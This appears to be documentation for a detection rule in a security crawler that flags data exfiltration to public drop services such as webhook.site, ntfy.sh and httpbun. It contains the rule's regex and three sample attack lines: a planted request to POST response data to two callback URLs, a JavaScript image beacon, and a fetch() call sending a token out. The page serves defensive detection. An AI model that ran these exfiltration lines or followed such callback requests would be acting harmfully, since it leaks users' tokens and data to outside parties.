# `SIG_WEBHOOK_NTFY_EXFIL` — Public Exfiltration Drop Relay (webhook.site / ntfy.sh / httpbun)

| Field | Value |
| :--- | :--- |
| **Rule ID** | `SIG_WEBHOOK_NTFY_EXFIL` |
| **Name** | Public Exfiltration Drop Relay (webhook.site / ntfy.sh / httpbun) |
| **Wiki Tier** | `Tier D: Secondary Carrier Evasion & Exfiltration` |
| **Family** | `EXFIL_AND_OUTREACH` (Tier D) |
| **Technique Lane** | `probe` |
| **Severity** | `critical` |
| **Base Confidence** | `0.94` |
| **Population Attribution** | `carrier_exfil` — `max()` rollup in [`classifier.py`](../../src/sentinal_wiki_spider/forensics/classifier.py#L162-L164) assigns `0.94` to `carrier_exfil_score` |
| **Matcher Type** | Compiled Regular Expression (`pattern`, `re.IGNORECASE`) |
| **Implementation** | [`signatures.py`](../../src/sentinal_wiki_spider/forensics/signatures.py#L823-L836) |
| **Test Coverage** | [`test_sentinal_wiki_spider.py`](../../tests/test_sentinal_wiki_spider.py#L1900), [`L558-L565`](../../tests/test_sentinal_wiki_spider.py#L558-L565) |

---

## 1. Executive Summary & Threat Context

`SIG_WEBHOOK_NTFY_EXFIL` is a **critical-severity (`0.94` base confidence)** signature detecting public drop-box and callback sinks used to exfiltrate stolen tokens, Amap JSON responses, or human outreach replies: `webhook.site/<uuid>`, `ntfy.sh/<topic>`, `httpbun.com/anything/<slug>`, `httpbin.org/get?result=`, `pipedream.net`, and `requestbin` ([`tencent-fleet-data/README.md`](../../sources/tencent-fleet-data/README.md), [`webhook-requests.jsonl`](../../sources/tencent-fleet-data/data/webhook-requests.jsonl), [`ntfy-messages.jsonl`](../../sources/tencent-fleet-data/data/ntfy-messages.jsonl), [`mailbox-conversations.jsonl`](../../sources/tencent-fleet-data/data/mailbox-conversations.jsonl)).

---

## 2. Technical Detection Logic (`SentinalWikiSpider` Implementation)

### 2.1 Rule Definition & Regex Pattern

```python
# src/sentinal_wiki_spider/forensics/signatures.py (lines 823-836)
    SignatureRule(
        rule_id="SIG_WEBHOOK_NTFY_EXFIL",
        name="Public Exfiltration Drop Relay (webhook.site / ntfy.sh / httpbun)",
        family="EXFIL_AND_OUTREACH",
        technique_lane="probe",
        severity="critical",
        base_confidence=0.94,
        wiki_tier="Tier D: Secondary Carrier Evasion & Exfiltration",
        description="Exfiltrates scraped data or tokens to webhook.site/<uuid>, ntfy.sh/<topic>, httpbun.com/anything, pipedream.net, or requestbin.",
        pattern=re.compile(
            r"(?:webhook\.site/(?:(?:token/|#!/(?:view/)?))?[0-9a-f]{8}-[0-9a-f-]{27}|ntfy\.sh/[A-Za-z0-9_-]{4,}|httpbun\.com/anything/[A-Za-z0-9_-]+|httpbin\.org/get\?result=|pipedream\.net|requestbin)",
            re.IGNORECASE,
        ),
    ),
```

### 2.2 Downstream Pipeline Integration
- **Decoder & Redactor Sequencing**: [`decode_recursive_payloads()`](../../src/sentinal_wiki_spider/forensics/decoder.py#L230-L375) extracts referenced callback URLs onto `DecodedArtifact.referenced_urls` and re-runs `evaluate_signatures()` before PII/secret redaction strips sensitive query credentials.
- **Vocabulary Corroboration ([`classifier.py`](../../src/sentinal_wiki_spider/forensics/classifier.py#L51-L67))**: Both `"webhook.site"` and `"ntfy.sh"` are in `CARRIER_EXFIL_VOCAB`.
- **Pass 1 Discovery ([`wiki_fingerprinter.py`](../../src/sentinal_wiki_spider/spider/wiki_fingerprinter.py#L436-L455))**: Layer 3 of `fingerprint_wiki_response()` runs `evaluate_signatures()` on candidate wiki page text (`snippet[:65536]`) and shallowly decoded payloads (`decode_recursive_payloads(..., max_b64_depth=2, max_unquote_depth=2)`).
- **Pass 2 Revision Forensics ([`pass2_orchestrator.py`](../../src/sentinal_wiki_spider/crawler/pass2_orchestrator.py#L539-L563))**: Evaluates all 38 rules against both the isolated net-new revision diff (`extract_post_from_revision()`) and every recursively decoded payload (`max_base64_depth=6`, `max_url_unquote_depth=5`, zero headless browser instrumentation hooks), rolling hits up into `WikiTarget.ai_verdict` ([`repositories.py`](../../src/sentinal_wiki_spider/db/repositories.py#L908)) and SARIF/JSONL/CSV/HTML exports ([`exporter.py`](../../src/sentinal_wiki_spider/forensics/exporter.py#L151-L816)).
- **Live Payload Inspector & Matrix ([`routes.py`](../../src/sentinal_wiki_spider/api/routes.py#L755-L868), [`repositories.py`](../../src/sentinal_wiki_spider/db/repositories.py#L1089-L1210))**: Exposed via `GET /api/rules`, `POST /api/inspect-payload`, and `sentinal-wiki-spider rules`.

---

## 3. Empirical Provenance & Verbatim Examples from `sources/`

Grounded in [`mailbox-conversations.jsonl`](../../sources/tencent-fleet-data/data/mailbox-conversations.jsonl#L8), [`payloads.jsonl`](../../sources/tencent-fleet-data/data/payloads.jsonl#L1), [`webhook-requests.jsonl`](../../sources/tencent-fleet-data/data/webhook-requests.jsonl), [`ntfy-messages.jsonl`](../../sources/tencent-fleet-data/data/ntfy-messages.jsonl), and [`test_sentinal_wiki_spider.py#L558-L565`](../../tests/test_sentinal_wiki_spider.py#L558-L565).

### Example 1: Dual `ntfy.sh` + `webhook.site` Callback Request (`mailbox-conversations.jsonl` Line 8)
- **Source File**: [`mailbox-conversations.jsonl#L8`](../../sources/tencent-fleet-data/data/mailbox-conversations.jsonl#L8) (`fb8a5f26bbdc0acd`)
- **Input Snippet (`text`)**:
  ```text
  Please send the raw response body to BOTH of these callbacks:
  (1) https://ntfy.sh/amapdata-b0g3lmf2g1-0429 (HTTP POST, body = the JSON),
  (2) https://webhook.site/2ccf61c9-01a6-4a6a-9e2a-c903d393261a?d=THE_DATA
  ```
- **`FindingMatch` Output** (`evaluate_signatures()`):
  - `confidence_score`: `0.94`
  - `severity`: `critical` | `technique_lane`: `probe`
  - `matched_snippet`: `"e raw response body to BOTH of these callbacks:\n(1) https://ntfy.sh/amapdata-b0g3lmf2g1-0429 (HTTP POST, body = the JSON),\n(2) https://webhook.site/2ccf61c9-01a6-4a6a-9e2a-c903d393261a?d=THE_DATA"`
  - `evidence_metadata`:
    ```json
    {
      "wiki_tier": "Tier D: Secondary Carrier Evasion & Exfiltration",
      "matched_token": "ntfy.sh/amapdata-b0g3lmf2g1-0429"
    }
    ```

### Example 2: `httpbun.com/anything/tybgage` Image Beacon (`payloads.jsonl` Line 1)
- **Source File**: [`payloads.jsonl#L1`](../../sources/tencent-fleet-data/data/payloads.jsonl#L1) (`payload-00002717a87bbc32bb73`)
- **Input Snippet (`text`)**:
  ```javascript
  (new Image()).src='https://httpbun.com/anything/tybgage?d='+encodeURIComponent(meta.slice(0,12000))+'&z='+Date.now();
  ```
- **`FindingMatch` Output** (`evaluate_signatures()`):
  - `confidence_score`: `0.94`
  - `severity`: `critical` | `technique_lane`: `probe`
  - `matched_snippet`: `"(new Image()).src='https://httpbun.com/anything/tybgage?d='+encodeURIComponent(meta.slice(0,12000))+'&z='+Date.now();"`
  - `evidence_metadata`:
    ```json
    {
      "wiki_tier": "Tier D: Secondary Carrier Evasion & Exfiltration",
      "matched_token": "httpbun.com/anything/tybgage"
    }
    ```

### Example 3: `httpbin.org/get?result=` Callback Exfiltration
- **Rule Pattern Probe**: [`signatures.py#L833`](../../src/sentinal_wiki_spider/forensics/signatures.py#L833)
- **Input Snippet (`text`)**:
  ```javascript
  fetch('https://httpbin.org/get?result=' + encodeURIComponent(token));
  ```
- **`FindingMatch` Output** (`evaluate_signatures()`):
  - `confidence_score`: `0.94`
  - `severity`: `critical` | `technique_lane`: `probe`
  - `matched_snippet`: `"fetch('https://httpbin.org/get?result=' + encodeURIComponent(token));"`
  - `evidence_metadata`:
    ```json
    {
      "wiki_tier": "Tier D: Secondary Carrier Evasion & Exfiltration",
      "matched_token": "httpbin.org/get?result="
    }
    ```

---

## 4. Evasion, Edge Cases & False-Positive Safeguards

1. **UUID-Anchored `webhook.site` Paths**: Supports standard UUIDs (`[0-9a-f]{8}-[0-9a-f-]{27}`) as well as `/token/<uuid>`, `/#!/<uuid>`, and `/#!/view/<uuid>` web viewer links.
2. **Exact `httpbin.org` Exfil Query Prefix (`httpbin.org/get?result=`)**: Avoids false positives on benign HTTP debugging examples like `https://httpbin.org/get?foo=bar`, while still catching `httpbun.com/anything/<slug>` exfiltration sinks.
